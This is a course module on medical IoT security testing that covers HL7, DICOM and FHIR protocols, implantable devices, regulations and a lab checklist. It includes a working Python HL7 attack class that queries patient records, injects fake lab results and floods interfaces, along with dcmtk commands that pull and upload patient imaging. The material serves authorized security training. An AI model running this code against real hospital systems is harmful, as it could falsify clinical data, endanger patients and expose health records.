# Medical Device IoT Security Testing

## Learning Objectives
- Understand medical device architectures, protocols, and regulations
- Identify attack surfaces in connected medical devices
- Test medical IoT networks (HL7, DICOM, FHIR)
- Assess implantable and wearable medical device security
- Navigate legal and ethical considerations in medical device testing

## 1. Medical IoT Landscape

### 1.1 Medical Device Categories
```
Medical IoT Device Types:
┌─────────────────────────────────────────────────────────┐
│ Category          │ Examples                  │ Risk    │
├─────────────────────────────────────────────────────────┤
│ Life-Critical     │ Insulin pumps, pacemakers │ Fatal   │
│ Implantable       │ Cardiac defibrillators    │ Fatal   │
│ Life-Supporting   │ Ventilators, dialysis     │ Fatal   │
│ Diagnostic        │ CT/MRI scanners, monitors │ High    │
│ Therapeutic       │ Infusion pumps, lasers    │ High    │
│ Wearable          │ CGMs, fitness monitors    │ Medium  │
│ Infrastructure    │ PACS, EMR terminals       │ High    │
│ Telehealth        │ Remote monitoring systems │ Medium  │
└─────────────────────────────────────────────────────────┘

Medical Network Architecture:
┌──────────┐    ┌──────────┐    ┌──────────┐    ┌──────────┐
│ Medical  │    │  Medical │    │  Clinical│    │  Cloud   │
│ Devices  │───>│  Network │───>│  Systems │───>│  EHR     │
│          │    │  (VLAN)  │    │  (HL7/   │    │          │
│ - Pumps  │    │          │    │   DICOM) │    │ - Epic   │
│ - Monitors│   │ - Firewall│   │          │    │ - Cerner │
│ - Imaging│    │ - IDS    │    │ - PACS   │    │ - Allscripts│
└──────────┘    └──────────┘    └──────────┘    └──────────┘
```

### 1.2 Medical Device Protocols
```
Healthcare Communication Protocols:

HL7 v2.x (Health Level Seven):
- Pipe-delimited text format: MSH|^~\&|SENDING|...
- Commonly unencrypted on TCP port 2575
- Used for: ADT, orders, results, billing

DICOM (Digital Imaging):
- Medical imaging transfer (CT, MRI, X-ray)
- Default port: 104 (unencrypted), 2762 (TLS)
- DIMSE services: C-STORE, C-FIND, C-MOVE, C-GET
- WADO-RS: Web Access to DICOM Objects (HTTP-based)

FHIR (Fast Healthcare Interoperability Resources):
- Modern REST API-based standard
- JSON/XML over HTTPS
- OAuth 2.0 / SMART on FHIR authorization
- Resources: Patient, Observation, Medication, etc.

IEEE 11073 (Personal Health Devices):
- Standard for health device communication
- Used in: blood pressure monitors, pulse oximeters, scales
- Transport: USB, Bluetooth HDP, ZigBee Health

Proprietary protocols:
- Many medical devices use custom binary protocols
- Often poorly documented and insecure
```

## 2. Medical Device Attack Surfaces

### 2.1 Network-Based Attacks
```bash
# Discovery of medical devices on network
nmap -sV -p 104,2575,2761,2762,8042,8080,11112 10.0.0.0/24

# HL7 discovery
nmap -sV -p 2575 --script hl7-info 10.0.0.0/24

# DICOM service discovery
nmap -sV -p 104,11112 --script dicom-ping 10.0.0.0/24
# Or use dedicated DICOM tools:
findscu -v -S -k QueryRetrieveLevel=STUDY -k PatientName="*" \
  -aet ATTACKER -aec TARGET_AE 10.0.0.100 104

# FHIR endpoint discovery
curl https://hospital.example.com/fhir/metadata
curl https://hospital.example.com/fhir/Patient?_count=10

# Medical device fingerprinting
# Many devices expose banners, UPnP/SSDP, mDNS
avahi-browse -all  # mDNS discovery for medical devices
```

### 2.2 HL7 Exploitation
```python
#!/usr/bin/env python3
"""HL7 message injection and manipulation"""

import socket

class HL7Attacker:
    MLLP_START = b'\x0b'  # VT (Vertical Tab)
    MLLP_END = b'\x1c\x0d'  # FS + CR

    def __init__(self, target, port=2575):
        self.target = target
        self.port = port

    def send_hl7(self, message):
        """Send HL7 message wrapped in MLLP"""
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.connect((self.target, self.port))
        # MLLP wrapping
        sock.send(self.MLLP_START + message.encode() + self.MLLP_END)
        response = sock.recv(4096)
        sock.close()
        return response

    def query_patient(self, patient_name="*"):
        """Query for patient records (QBP^Q22)"""
        msg = (
            "MSH|^~\\&|ATTACKER|ATTACKER_FAC|TARGET|TARGET_FAC|"
            "20240101120000||QBP^Q22|MSG001|P|2.5\r"
            f"QPD|Q22^Patient Demographics|Q001|@PID.5.1^{patient_name}\r"
            "RCP|I||"
        )
        response = self.send_hl7(msg)
        print(f"[*] Patient query response: {response}")
        return response

    def inject_fake_result(self, patient_id, test="glucose", value="500"):
        """Inject fake lab result (CRITICAL - demo only!)"""
        msg = (
            "MSH|^~\\&|ATTACKER|ATTACKER_FAC|TARGET|TARGET_FAC|"
            f"20240101120000||ORU^R01|MSG002|P|2.5\r"
            f"PID|1||{patient_id}||DOE^JOHN\r"
            f"OBR|1|ORD001|RES001|{test}|||20240101120000\r"
            f"OBX|1|NM|{test}||{value}|mg/dL|70-100|H|||F"
        )
        response = self.send_hl7(msg)
        print(f"[*] Fake result injection response: {response}")
        return response

    def dos_flood(self, count=1000):
        """Flood HL7 interface (test rate limiting)"""
        for i in range(count):
            msg = (
                "MSH|^~\\&|ATTACKER|ATTACKER_FAC|TARGET|TARGET_FAC|"
                f"20240101120000||ADT^A01|MSG{i:06d}|P|2.5\r"
                f"PID|1||FAKE{i:06d}||STRESS^TEST"
            )
            try:
                self.send_hl7(msg)
            except:
                print(f"[*] Failed at message {i}")
                break

# AUTHORIZED TESTING ONLY
attacker = HL7Attacker("10.0.0.100", 2575)
attacker.query_patient("DOE*")
```

### 2.3 DICOM Exploitation
```bash
# DICOM security testing with dcmtk toolkit
sudo apt install dcmtk

# Echo test (verify DICOM connectivity)
echoscu -v -aet ATTACKER -aec TARGET_AE 10.0.0.100 104

# Query all patients
findscu -v -S -k QueryRetrieveLevel=PATIENT -k PatientName="*" \
  -k PatientID -k PatientBirthDate \
  -aet ATTACKER -aec TARGET_AE 10.0.0.100 104

# Query all studies
findscu -v -S -k QueryRetrieveLevel=STUDY -k StudyDate="" \
  -k StudyDescription -k PatientName="" \
  -aet ATTACKER -aec TARGET_AE 10.0.0.100 104

# Download medical images
movescu -v -S -k QueryRetrieveLevel=STUDY \
  -k StudyInstanceUID="1.2.3.4.5" \
  -aet ATTACKER -aec TARGET_AE --port 11113 10.0.0.100 104

# Store (upload) a DICOM file to target
storescu -v -aet ATTACKER -aec TARGET_AE 10.0.0.100 104 modified_image.dcm

# DICOM files contain PHI (Protected Health Information):
# Patient name, DOB, SSN, medical record numbers
# Extract metadata:
dcmdump medical_image.dcm | grep -i "patient\|name\|birth\|id"
```

## 3. Implantable Device Security

### 3.1 Implantable Medical Device Risks
```
Implantable Device Attack Surfaces:
┌─────────────────────────────────────────────────────┐
│ Device        │ Communication  │ Attack Vector       │
├─────────────────────────────────────────────────────┤
│ Pacemaker     │ MICS (402MHz)  │ Wireless command    │
│               │ BLE            │ injection, DoS      │
│ Insulin Pump  │ 900MHz, BLE    │ Dose manipulation   │
│ ICD (Defib)   │ MICS, BLE     │ Shock/inhibit       │
│ Neurostimulator│ BLE, NFC      │ Parameter change    │
│ Cochlear      │ RF, BLE        │ Firmware attack     │
└─────────────────────────────────────────────────────┘

CRITICAL ETHICAL NOTES:
- NEVER test on devices connected to patients
- Use manufacturer test/demo units only
- Coordinate with manufacturer security teams
- Follow responsible disclosure processes
- Consider ICS-CERT and FDA for reporting
```

### 3.2 Wearable Medical Device Testing
```bash
# Wearable medical devices (CGM, fitness, BP monitors)
# Often use BLE for communication

# Scan for medical BLE devices
sudo hcitool lescan
# Look for device names containing medical terms

# BLE GATT enumeration (see Module 07 BLE section)
# Medical devices use standard health profiles:
# - Blood Pressure: 0x1810
# - Heart Rate: 0x180D
# - Health Thermometer: 0x1809
# - Glucose: 0x1808
# - Pulse Oximeter: 0x1822

# Using gatttool
gatttool -b <MAC> -I
> connect
> primary  # List services
> characteristics 0x1810  # Blood pressure characteristics
```

## 4. Legal and Ethical Framework

### 4.1 Regulatory Landscape
```
Medical Device Security Regulations:

US:
- FDA Pre-market Cybersecurity Guidance (2023)
- FDA Post-market Cybersecurity Guidance
- HIPAA Security Rule (PHI protection)
- NIST Cybersecurity Framework for Healthcare

EU:
- EU MDR (Medical Device Regulation) 2017/745
- NIS2 Directive (healthcare as essential service)
- GDPR (patient data protection)

Standards:
- IEC 62443: Industrial Communication Networks Security
- IEC 80001: Risk Management for IT-Networks with Medical Devices
- UL 2900: Software Cybersecurity Standard
- AAMI TIR57: Medical Device Cybersecurity Principles

Responsible Testing:
1. Written authorization from device owner/manufacturer
2. Use isolated test network (never production clinical network)
3. Use test/demo devices (never patient-connected devices)
4. Coordinate with manufacturer security team
5. Follow FDA coordinated disclosure program
6. Report to ICS-CERT for critical vulnerabilities
```

## 5. Hands-On Lab: Medical Device Assessment

### Exercise Checklist
1. Set up isolated test network with medical device simulators
2. Discover DICOM and HL7 services on the network
3. Query DICOM server for patient studies
4. Send HL7 messages and analyze responses
5. Scan for medical BLE devices and enumerate GATT profiles
6. Test for default credentials on medical device web interfaces
7. Assess network segmentation between medical and general IT
8. Test FHIR API endpoints for authentication and authorization
9. Document all findings with CVSS scores and remediation
10. Create a medical device security assessment report

## Summary
- Medical devices have unique risk profiles (patient safety)
- HL7 and DICOM are often unencrypted and unauthenticated
- Implantable devices require extreme caution and ethics
- BLE medical profiles expose sensitive health data
- Regulatory compliance (FDA, HIPAA) shapes testing scope
- Always use isolated test environments and authorized testing
- Patient safety is the top priority in all medical device testing

---
*Next: [ICS/SCADA Security](ics-scada-security.md)*
